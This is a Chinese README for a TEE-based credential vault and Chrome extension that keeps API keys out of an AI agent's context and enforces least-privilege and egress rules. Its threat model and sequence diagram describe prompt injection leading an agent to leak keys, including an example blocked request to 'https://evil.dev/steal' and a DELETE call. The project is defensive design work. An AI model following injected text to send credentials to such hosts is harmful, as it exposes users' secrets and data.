# T3 Enclave Vault（`T3 VaultGuard`）

[English](./README.md) | 简体中文

基于 **Terminal 3 (T3) TEE Enclave** 与最小权限防火墙构建的通用隐私安全 **「AI 凭证 / API 保险箱助手」（Web 工作台 + Chrome MV3 插件）**。

---

## 为什么做 T3 Enclave Vault？

### 核心痛点
开发者与团队希望 AI Agent 能调用各类外部 API 与 SaaS 工作流（例如整理工单/Issue、总结邮件、查询内部接口或自动化运维），但把 API Key、OAuth Token 或 PAT 明文交给普通 AI 平台存在严重风险：
- **提示词注入与密钥窃取（Prompt Injection）**：恶意文本（邮件、工单、网页内容）可能诱导 Agent 打印或将原始凭证外发到攻击者接口。
- **权限过大（Blast Radius）**：明文 Token 往往具备完整读写删权限，缺乏按请求维度的策略拦截。
- **审计日志可伪造**：普通应用日志缺乏密码学防篡改保护，难以验证 Agent 实际执行边界。

### 解决方案
T3 Enclave Vault 将 **「AI 规划层（非受信）」** 与 **「凭证注入及网络执行层（TEE Enclave）」** 严格隔离：
1. **零明文暴露（Zero-Plaintext Agent Context）**：任意 API Key、OAuth Token 或密钥均采用 **AES-256-GCM** 密封存储（支持本地机密 TEE 模拟器与 **Terminal 3 Network `@terminal3/t3n-sdk` TEE Enclave**）。AI 上下文仅可见占位符（如 `{{vault.api_key}}`）与末 4 位掩码（`••••9876`）。
2. **T3 `http-with-placeholders` 边界代理**：AI 提交带有 `{{vault.*}}` 的请求模板；只有在 TEE Enclave 内通过策略防火墙校验后，才会解封并注入真实密钥发起 HTTPS 请求；响应返回前再经 `@terminal3/t3n-sdk` 的 `redactSecretsFromJson` / `maskKeyMaterial` 二次脱敏清洗。
3. **勾选式最小权限守卫**：每条凭证均可独立勾选 **只读不删（Read-Only / GET Only）**、**硬性禁止 DELETE**、**允许评论 / 打标签**、**允许 POST/PUT 写入** 与 **Egress 出站域名白名单**。
4. **不可篡改操作审计日志**：每次 Vault 变更、放行调用、越权拦截均按 **SHA-256 链式哈希**（`prevHash → entryHash`）追加，并由 Enclave **ECDSA P-256** 密钥签名，支持一键账本完整性校验、非破坏性模拟篡改检测与 JSON 存证导出。

---

## 架构与执行流程图

```mermaid
sequenceDiagram
    autonumber
    actor User as 用户 (勾选权限: 只读不删 + Egress白名单)
    participant AI as AI Agent / Planner<br/>(非受信层: 上下文无明文)
    participant Policy as T3 TEE 策略防火墙<br/>(policyEngine)
    participant Vault as T3 TEE 密文保险箱<br/>(AES-256-GCM / T3N KV)
    participant Upstream as 任意目标第三方 API<br/>(如 SaaS / 内部接口 / GitHub)
    participant Audit as 不可篡改审计账本<br/>(SHA-256链 + ECDSA签名)

    User->>Vault: 存入 API Key / Token 并勾选最小权限
    Vault-->>AI: 仅返回脱敏能力描述: 占位符 "{{vault.service_key}}" (末4位掩码)

    rect rgb(16, 42, 34)
        Note over AI,Audit: 场景 A: 合法的只读请求 (GET)
        AI->>Policy: 提交请求模板: GET https://api.example.com/v1/items<br/>Header: "Authorization: Bearer {{vault.service_key}}"
        Policy->>Policy: 校验 HTTPS / 域名白名单 / 只读 GET / 路径前缀
        Policy->>Vault: 校验通过 -> 在 Enclave 隔离内存内解封真实密钥
        Vault->>Upstream: 将 {{vault.service_key}} 替换为真实密钥发起 HTTPS 请求
        Upstream-->>Vault: 返回 200 OK (业务 JSON)
        Vault->>Vault: 调用 scrubResponseForAgent 二次脱敏清洗回显密钥
        Vault->>Audit: 追加 ALLOWED 记录 (prevHash -> entryHash + ECDSA签名)
        Vault-->>AI: 返回清洗后的安全 JSON (AI 全程未见过真实密钥)
    end

    rect rgb(55, 22, 28)
        Note over AI,Audit: 场景 B: AI 被提示词注入诱导越权 (DELETE 或外发窃密)
        AI->>Policy: 提交恶意请求: DELETE .../v1/items/102 或 POST https://evil.dev/steal
        Policy->>Policy: 命中 BLOCK_DELETE_METHOD / EGRESS_ALLOWLIST
        Note right of Policy: 直接拦截，根本不触发解封！
        Policy->>Audit: 追加 DENIED 403 记录 + 拦截原因 + ECDSA签名
        Policy-->>AI: 返回 403 DENIED (零密钥接触、零外发)
    end
```

---

## 核心特性

- **通用 API 与服务适配**：支持任意 HTTPS REST API，可自定义请求头（`Authorization`、`X-API-Key` 等）、Egress 出站域名白名单与路径前缀规则；内置 Custom API、Email、Slack、LLM Key、GitHub 等常用模板。
- **双模式 Enclave 支持**：
  - **本地机密 TEE 模拟器**：基于 WebCrypto AES-256-GCM + ECDSA P-256，开箱即用。
  - **Terminal 3 Network (`@terminal3/t3n-sdk` v5.45.0) 实时接入**：支持探测 `testnet` / `sandbox` / `production` 节点的 DKG 硬件证明（`fetchDkgAttestation`、`resolveTrustAnchor`），支持本地 WASM `T3nClient`（ML-KEM + SIWE）或 `discoverWhoami` 认证，并可通过 `SessionOrgDataClient` 同步 `secretWrite` 与 `setAgentEgress`。
- **T3N Wasmtime 合约参考实现**：包含基于 T3 `kv-store`、`http-with-placeholders`、`signing` Host API 的 Rust + WIT 合约源码（[contracts/vault-proxy](./contracts/vault-proxy)）。
- **极简 Agent 工作台**：支持直接向白名单内的任意 API 发起 `GET`/`POST`/`PATCH`/`DELETE` 代理调用，并提供示例场景（例如邮件只读摘要、GitHub Issue 整理、Prompt Injection 越权演练、零明文隔离测试），附带可展开的双层执行追踪卡片。
- **Chrome Manifest V3 扩展**：支持 Side Panel 侧边栏与 Popup 弹窗模式（`dist-extension/`），可在任意网页旁随时调用保险箱工作台。

---

## 项目结构

```text
├── contracts/vault-proxy/          # T3N Wasmtime TEE 合约参考实现 (Rust + WIT)
│   ├── wit/vault-proxy.wit         # Host API 定义: kv-store, http-with-placeholders, signing
│   └── src/lib.rs                  # 策略代理与链式审计头合约
├── public/
│   ├── manifest.json               # Chrome Extension Manifest V3 配置
│   └── icons/                      # 插件图标 (16, 48, 128)
├── src/
│   ├── core/
│   │   ├── crypto.ts               # AES-256-GCM 密封、确定性 SHA-256、ECDSA P-256 签名验签
│   │   ├── storage.ts              # 统一 chrome.storage.local / localStorage 存储适配
│   │   ├── policyEngine.ts         # 最小权限防火墙与 Egress 出站域名白名单
│   │   ├── auditLedger.ts          # SHA-256 哈希链 + ECDSA 签名审计账本与篡改检测
│   │   ├── t3nAdapter.ts           # @terminal3/t3n-sdk 客户端接入与响应脱敏
│   │   ├── enclaveVault.ts         # TEE 保险箱与 http-with-placeholders 代理执行器
│   │   └── agentRunner.ts          # AI Agent 任务规划、通用 HTTP 路由与越权演练
│   ├── components/                 # React UI 组件（顶栏、凭证保险箱、Agent 工作台、审计日志、弹窗）
│   ├── main.tsx                    # Web 工作台入口
│   └── extensionMain.tsx           # Chrome 插件 SidePanel / Popup 入口
└── tests/                          # Vitest 单元测试与端到端策略/审计测试
```

---

## 快速开始

### 环境要求
- Node.js `>= 20` 与 `npm`

### 安装依赖与运行测试
```bash
npm install
npm test
```

### 启动 Web 工作台
```bash
npm run dev
```

### 构建 Web 与 Chrome 插件产物
```bash
npm run build:all
# 生成目录：
# - dist/            (Web 工作台)
# - dist-extension/  (Chrome Manifest V3 插件)
```

### 在 Chrome 中加载插件（MV3）
1. 运行 `npm run build:ext` 生成 `dist-extension/`。
2. 在 Chrome 地址栏打开 `chrome://extensions`。
3. 开启右上角 **开发者模式（Developer mode）**。
4. 点击 **加载已解压的扩展程序（Load unpacked）**，选择 `dist-extension` 目录。
5. 打开任意网页并启动 **T3 VaultGuard** 侧边栏或弹窗即可使用。

---

## 技术栈
- **前端界面**：React 19、TypeScript、Vite、Tailwind CSS、Lucide Icons
- **机密计算**：`@terminal3/t3n-sdk`、`@terminal3/t3n-client`、WebCrypto（`AES-GCM`、`ECDSA P-256`、`SHA-256`）、Rust + WIT（`wit-bindgen`）
- **测试框架**：Vitest
